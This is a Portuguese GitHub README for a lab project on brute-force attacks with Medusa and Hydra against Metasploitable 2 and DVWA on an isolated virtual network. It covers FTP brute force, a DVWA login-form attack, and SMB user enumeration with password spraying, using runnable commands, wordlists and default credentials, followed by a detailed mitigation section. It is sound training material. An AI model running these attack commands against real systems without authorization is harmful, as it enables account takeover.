# Ataques de Força Bruta com Medusa em Ambiente Controlado (Kali Linux)

> **Projeto prático de segurança ofensiva — laboratório isolado.**
> Simulação de ataques de força bruta a serviços **FTP**, **Web (DVWA)** e **SMB**, com enumeração de usuários e medidas de mitigação.
> Ferramentas: **Kali Linux** + **Medusa** · Alvos: **Metasploitable 2** / **DVWA**.

---

## ⚠️ Aviso Legal e Ético

Todo o conteúdo deste repositório destina-se **exclusivamente a fins educacionais** e deve ser executado em um **ambiente de laboratório isolado e controlado**, composto por máquinas virtuais próprias e rede interna (host-only), sem acesso à internet.

**Executar ataques de força bruta contra sistemas, redes ou contas sem autorização explícita e por escrito é crime** (no Brasil, ver Lei nº 12.737/2012 — "Lei Carolina Dieckmann" — e Marco Civil da Internet). O autor não se responsabiliza pelo uso indevido das técnicas aqui documentadas.

> Pratique apenas em sistemas que você mesmo provisionou (Metasploitable 2 / DVWA) dentro da sua própria rede virtual.

---

## 📑 Sumário

1. [Objetivos de Aprendizagem](#-objetivos-de-aprendizagem)
2. [Visão Geral do Laboratório](#-visão-geral-do-laboratório)
3. [Topologia da Rede](#-topologia-da-rede)
4. [Configuração do Ambiente (Passo a Passo)](#-configuração-do-ambiente-passo-a-passo)
5. [Entendendo a Ferramenta Medusa](#-entendendo-a-ferramenta-medusa)
6. [Wordlists](#-wordlists)
7. [Cenário 1 — Força Bruta em FTP](#-cenário-1--força-bruta-em-ftp)
8. [Cenário 2 — Força Bruta em Formulário Web (DVWA)](#-cenário-2--força-bruta-em-formulário-web-dvwa)
9. [Cenário 3 — Password Spraying em SMB + Enumeração](#-cenário-3--password-spraying-em-smb--enumeração)
10. [Validação de Acessos Obtidos](#-validação-de-acessos-obtidos)
11. [Medidas de Mitigação e Prevenção](#-medidas-de-mitigação-e-prevenção)
12. [Reflexões e Aprendizados](#-reflexões-e-aprendizados)
13. [Referências](#-referências)

---

## 🎯 Objetivos de Aprendizagem

Ao concluir este projeto, espera-se demonstrar a capacidade de:

- ✅ **Compreender ataques de força bruta** em diferentes serviços (FTP, Web, SMB);
- ✅ **Utilizar Kali Linux e Medusa** para auditoria de segurança em ambiente controlado;
- ✅ **Documentar processos técnicos** de forma clara e estruturada;
- ✅ **Reconhecer vulnerabilidades comuns** e propor medidas de mitigação;
- ✅ **Utilizar o GitHub** como portfólio técnico para compartilhar documentação e evidências.

---

## 🧪 Visão Geral do Laboratório

| Componente | Função | Papel |
|---|---|---|
| **Kali Linux** | Distribuição de pentest | **Atacante** (executa o Medusa) |
| **Metasploitable 2** | VM Linux intencionalmente vulnerável | **Alvo** (FTP, SMB, serviços diversos) |
| **DVWA** | *Damn Vulnerable Web Application* | **Alvo** (formulário de login web) |
| **VirtualBox** | Hipervisor | Hospeda as VMs |
| **Rede host-only** | Rede interna isolada | Conecta as VMs sem acesso à internet |

> **Nota:** o DVWA já vem pré-instalado no Metasploitable 2 (acessível via navegador em `http://<IP_METASPLOITABLE>/dvwa/`). Alternativamente, pode ser instalado em um contêiner/VM à parte.

---

## 🌐 Topologia da Rede

```
                 ┌───────────────────────────────────────────┐
                 │        Rede Interna / Host-Only            │
                 │        (ex.: 192.168.56.0/24)              │
                 │                                            │
   ┌─────────────┴─────────────┐          ┌──────────────────┴────────────┐
   │        KALI LINUX         │          │       METASPLOITABLE 2         │
   │        (Atacante)         │ ───────► │           (Alvo)               │
   │   IP: 192.168.56.101      │          │   IP: 192.168.56.102           │
   │                           │          │   Serviços: FTP(21), SMB(139/  │
   │   Ferramenta: Medusa      │          │   445), HTTP(80 → DVWA), etc.  │
   └───────────────────────────┘          └────────────────────────────────┘
```

> Os IPs são exemplos. Confirme os endereços reais com `ip a` (Kali) e `ifconfig` (Metasploitable).

---

## 🛠️ Configuração do Ambiente (Passo a Passo)

### 1. Instalar o VirtualBox
- Baixar e instalar o [Oracle VirtualBox](https://www.virtualbox.org/).

### 2. Importar as VMs
- **Kali Linux:** baixar a imagem pré-configurada para VirtualBox no [site oficial da Kali](https://www.kali.org/get-kali/#kali-virtual-machines).
- **Metasploitable 2:** baixar o `.zip`, extrair e abrir o arquivo `.vmdk` criando uma nova VM Linux de 64 bits que use esse disco existente.

### 3. Configurar a rede host-only (isolamento)
No VirtualBox:
1. **Arquivo → Ferramentas → Gerenciador de Rede** → criar uma rede *Host-Only* (ex.: `vboxnet0`).
2. Em cada VM: **Configurações → Rede → Adaptador 1 → Conectado a: "Rede somente de hospedeiro (Host-only)"**.
3. (Opcional) Desabilitar qualquer adaptador NAT/Bridge para garantir que o laboratório não tenha acesso à internet.

### 4. Credenciais padrão das VMs
| VM | Usuário | Senha |
|---|---|---|
| Metasploitable 2 | `msfadmin` | `msfadmin` |
| Kali Linux (imagem oficial) | `kali` | `kali` |

### 5. Descobrir e validar os IPs
```bash
# No Kali
ip a

# No Metasploitable 2
ifconfig

# Verificar conectividade entre as VMs
ping -c 4 192.168.56.102

# Enumerar serviços/portas abertas no alvo
nmap -sV 192.168.56.102
```

---

## 🔧 Entendendo a Ferramenta Medusa

O **Medusa** é um brute-forcer de login paralelo, modular e rápido, já incluso no Kali Linux.

### Sintaxe geral
```bash
medusa -h <ALVO> -u <USUARIO> -P <WORDLIST_SENHAS> -M <MODULO> [opções]
```

### Principais parâmetros
| Parâmetro | Descrição |
|---|---|
| `-h` | Host alvo (IP único) |
| `-H` | Arquivo com lista de hosts |
| `-u` | Usuário único |
| `-U` | Arquivo (wordlist) com lista de usuários |
| `-p` | Senha única |
| `-P` | Arquivo (wordlist) com lista de senhas |
| `-M` | Módulo do serviço (`ftp`, `ssh`, `smbnt`, `http`, etc.) |
| `-m` | Parâmetros específicos do módulo (ex.: formulário web) |
| `-t` | Número de threads (logins paralelos) |
| `-f` | Para ao encontrar o primeiro login válido no host |
| `-F` | Para após encontrar o primeiro login válido em qualquer host |
| `-O` | Arquivo de saída para registrar resultados |
| `-v` | Nível de verbosidade |
| `-n` | Porta não padrão |

### Listar módulos disponíveis
```bash
medusa -d
```

---

## 📝 Wordlists

Para o laboratório, criam-se wordlists simples e didáticas. Em cenários reais costuma-se usar listas maiores (ex.: `rockyou.txt`, disponível em `/usr/share/wordlists/rockyou.txt.gz`).

### `usuarios.txt` (exemplo)
```
root
admin
msfadmin
user
service
ftp
guest
postgres
```

### `senhas.txt` (exemplo)
```
123456
password
admin
msfadmin
root
toor
abc123
qwerty
letmein
senha123
```

> **Dica:** mantenha as wordlists pequenas no laboratório para que os testes terminem rápido e sejam fáceis de auditar. Gere wordlists personalizadas com ferramentas como `crunch` ou `cewl` quando necessário.

---

## 🎯 Cenário 1 — Força Bruta em FTP

**Objetivo:** descobrir credenciais válidas do serviço FTP (porta 21) do Metasploitable 2.

### Passo 1 — Confirmar o serviço
```bash
nmap -p 21 -sV 192.168.56.102
```

### Passo 2 — Ataque com usuário conhecido e wordlist de senhas
```bash
medusa -h 192.168.56.102 -u msfadmin -P senhas.txt -M ftp -t 4 -f -O resultado_ftp.txt
```

### Passo 3 — Ataque combinando wordlists de usuários e senhas
```bash
medusa -h 192.168.56.102 -U usuarios.txt -P senhas.txt -M ftp -t 4 -O resultado_ftp_full.txt
```

### Interpretando a saída
Uma linha como:
```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```
indica uma credencial válida encontrada.

---

## 🎯 Cenário 2 — Força Bruta em Formulário Web (DVWA)

**Objetivo:** automatizar tentativas de login no formulário HTTP do DVWA.

> ⚠️ O módulo web do Medusa é mais sensível. Muitos preferem o **Hydra** para formulários HTTP POST. Abaixo documentamos ambas as abordagens.

### Preparação
1. Acessar `http://192.168.56.102/dvwa/` no navegador do Kali.
2. Login inicial padrão do DVWA: `admin` / `password`.
3. Definir **DVWA Security** como **Low** (menu *DVWA Security*).
4. Identificar os parâmetros do formulário (via *Inspecionar elemento* ou proxy como Burp Suite):
   - Campos: `username`, `password`, `Login=Login`
   - Página: `/dvwa/login.php`
   - Mensagem de falha: `Login failed`

### Capturar o cookie de sessão (PHPSESSID)
O DVWA exige um cookie de sessão válido para que as tentativas sejam processadas. Capture-o no navegador (DevTools → Application → Cookies) ou via Burp.

### Abordagem A — Hydra (recomendada para HTTP POST)
```bash
hydra -l admin -P senhas.txt 192.168.56.102 \
  http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed:H=Cookie: PHPSESSID=<SEU_COOKIE>; security=low"
```

### Abordagem B — Medusa (módulo web-form)
```bash
medusa -h 192.168.56.102 -u admin -P senhas.txt -M web-form \
  -m FORM:"login.php" \
  -m DENY-SIGNAL:"Login failed" \
  -m FORM-DATA:"post?username=&password=&Login=Login"
```

> **Observação:** a sintaxe exata do módulo `web-form` varia conforme a versão do Medusa. Em testes práticos, o Hydra tende a ser mais estável para formulários do DVWA.

### Interpretando a saída
Uma credencial válida aparece como `[SUCCESS]` (Medusa) ou destacada em verde com a senha (Hydra).

---

## 🎯 Cenário 3 — Password Spraying em SMB + Enumeração

**Password spraying** inverte a lógica da força bruta tradicional: em vez de testar muitas senhas contra um usuário (o que dispara bloqueios de conta), testa-se **uma única senha comum contra muitos usuários**, reduzindo a chance de bloqueio.

### Passo 1 — Enumerar usuários via SMB
```bash
# Enumeração com enum4linux
enum4linux -U 192.168.56.102

# Alternativas
nmap --script smb-enum-users -p 445 192.168.56.102
crackmapexec smb 192.168.56.102 --users
```

Salvar os usuários descobertos em `usuarios_smb.txt`.

### Passo 2 — Password spraying com Medusa
```bash
# Uma senha contra todos os usuários enumerados
medusa -h 192.168.56.102 -U usuarios_smb.txt -p msfadmin -M smbnt -t 1 -O resultado_smb.txt
```

> Use `-t 1` (baixa paralelização) e, em cenários reais, respeite janelas de tempo entre tentativas para não disparar políticas de bloqueio.

### Passo 3 — Validar com várias senhas comuns (opcional)
```bash
medusa -h 192.168.56.102 -U usuarios_smb.txt -P senhas.txt -M smbnt -t 1 -O resultado_smb_full.txt
```

### Validar acesso SMB obtido
```bash
smbclient -L //192.168.56.102 -U msfadmin
crackmapexec smb 192.168.56.102 -u msfadmin -p msfadmin
```

---

## ✅ Validação de Acessos Obtidos

Encontrar a credencial é só o primeiro passo — é preciso **comprovar o acesso**.

### FTP
```bash
ftp 192.168.56.102
# Autenticar com a credencial encontrada e listar arquivos
ftp> ls
ftp> pwd
```

### Web (DVWA)
- Autenticar manualmente no navegador com a credencial encontrada e confirmar o acesso ao painel.

### SMB
```bash
smbclient //192.168.56.102/<compartilhamento> -U <usuario>
```

> **Evidências para o portfólio:** registre capturas de tela da saída do Medusa (`[SUCCESS]`), do login bem-sucedido e dos arquivos de saída (`-O`). Nunca inclua credenciais reais de sistemas de produção.

---

## 🛡️ Medidas de Mitigação e Prevenção

As vulnerabilidades exploradas acima têm contramedidas bem estabelecidas:

### Contra força bruta (geral)
- **Políticas de senha forte:** comprimento mínimo, complexidade e proibição de senhas comuns/vazadas.
- **Bloqueio de conta (account lockout):** bloquear temporariamente após N tentativas falhas.
- **Rate limiting / throttling:** atrasar respostas e limitar tentativas por IP/tempo.
- **MFA (autenticação multifator):** mesmo com a senha correta, o atacante não acessa.
- **Fail2Ban:** monitora logs e bane IPs com múltiplas falhas (`/etc/fail2ban/jail.local`).
- **Monitoramento e alertas:** SIEM/logs para detectar picos de tentativas de login.

### Específicas por serviço
| Serviço | Mitigação |
|---|---|
| **FTP** | Substituir por **SFTP/FTPS** (criptografado); desabilitar login anônimo; restringir por IP; usar chaves em vez de senhas. |
| **Web (DVWA)** | CAPTCHA após falhas; tokens CSRF; rate limiting; WAF; bloqueio progressivo; logging de tentativas. |
| **SMB** | Desabilitar SMBv1; política de bloqueio de conta; segmentação de rede; desabilitar contas não usadas; monitorar password spraying (vários usuários, mesma senha). |

### Boas práticas estruturais
- **Princípio do menor privilégio** nas contas de serviço.
- **Desabilitar/renomear contas padrão** (`admin`, `root` quando possível).
- **Segmentação de rede** para limitar o alcance lateral de um atacante.
- **Atualização constante** de sistemas e serviços.

---

## 💭 Reflexões e Aprendizados

- A força bruta é **barulhenta** e facilmente detectável — por isso o foco defensivo em logging e alertas é tão eficaz.
- O **password spraying** demonstra como atacantes contornam o bloqueio de conta: a defesa precisa correlacionar tentativas por *senha*, não só por *usuário*.
- **Serviços legados** (FTP em texto plano, SMBv1) continuam sendo vetores reais; a mitigação muitas vezes é simplesmente **modernizar o protocolo**.
- Credenciais padrão (`msfadmin/msfadmin`, `admin/password`) são uma das causas mais comuns de comprometimento — a higiene básica de senhas resolve grande parte do risco.
- Ferramentas como o Medusa são **duais**: a mesma técnica que audita a própria infraestrutura pode causar dano se usada sem autorização. O que separa o profissional de segurança do criminoso é **escopo, autorização e ética**.

---

## 📚 Referências

- [Documentação oficial do Medusa (JoMo-Kun/foofus)](http://foofus.net/goons/jmk/medusa/medusa.html)
- [Kali Linux — Get Kali](https://www.kali.org/get-kali/)
- [Metasploitable 2 (Rapid7)](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [OWASP — Brute Force Attack](https://owasp.org/www-community/attacks/Brute_force_attack)
- [OWASP — Credential Stuffing Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Credential_Stuffing_Prevention_Cheat_Sheet.html)
- [Fail2Ban](https://github.com/fail2ban/fail2ban)

---

> **Projeto de estudo** · Documentação técnica para portfólio de segurança ofensiva.
> Executado em ambiente de laboratório isolado, para fins exclusivamente educacionais.
